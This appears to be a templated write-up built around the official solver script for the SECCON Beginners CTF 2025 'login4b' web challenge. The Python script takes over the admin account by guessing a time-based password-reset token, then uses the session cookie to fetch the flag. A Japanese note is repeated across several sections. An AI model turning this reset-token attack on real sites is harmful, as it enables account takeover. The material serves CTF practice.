# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E390FB0E59900BE`
> Repository: SECCON/SECCON_Beginners_CTF_2025
> Original path: web/login4b/solver/solver.py
> Source: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/login4b/solver/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SECCON Beginners CTF 2025
**Difficulty:** 

## Description

注意: ネットワーク環境によってはこのsolverが動かないことがあります。その場合は'token': int(time.time())の値を調整してください。

## Concept

注意: ネットワーク環境によってはこのsolverが動かないことがあります。その場合は'token': int(time.time())の値を調整してください。

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation

## Phases

### analysis: Review the documented script

注意: ネットワーク環境によってはこのsolverが動かないことがあります。その場合は'token': int(time.time())の値を調整してください。

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
# 注意: ネットワーク環境によってはこのsolverが動かないことがあります。その場合は'token': int(time.time())の値を調整してください。
import requests
import time

ENDPOINT = 'http://login4b.challenges.beginners.seccon.jp'

headers = {
    'Accept': '*/*',
    'Content-Type': 'application/json',
}

data = {
    'username': 'admin',
    'token': int(time.time()),
    'newPassword': 'testtesttest'
}
print("token:", data['token'])

response = requests.post( f'{ENDPOINT}/api/reset-request', headers=headers, json=data)
response = requests.post( f'{ENDPOINT}/api/reset-password', headers=headers, json=data)

if response.status_code == 200:
    session_cookies = response.cookies.get_dict()
    print("Session Cookies:", session_cookies)

    flag_response = requests.get(f'{ENDPOINT}/api/get_flag', cookies=session_cookies)

    if flag_response.status_code == 200:
        print("Flag Response:", flag_response.text)
    else:
        print("Failed to retrieve flag:", flag_response.status_code)
else:
    print("Failed to reset password:", response.status_code)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `SECCON/SECCON_Beginners_CTF_2025`
- Path: `web/login4b/solver/solver.py`
- Commit: `4634eb65935a085def1c88abab2c67752d5fe822`
- URL: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/login4b/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
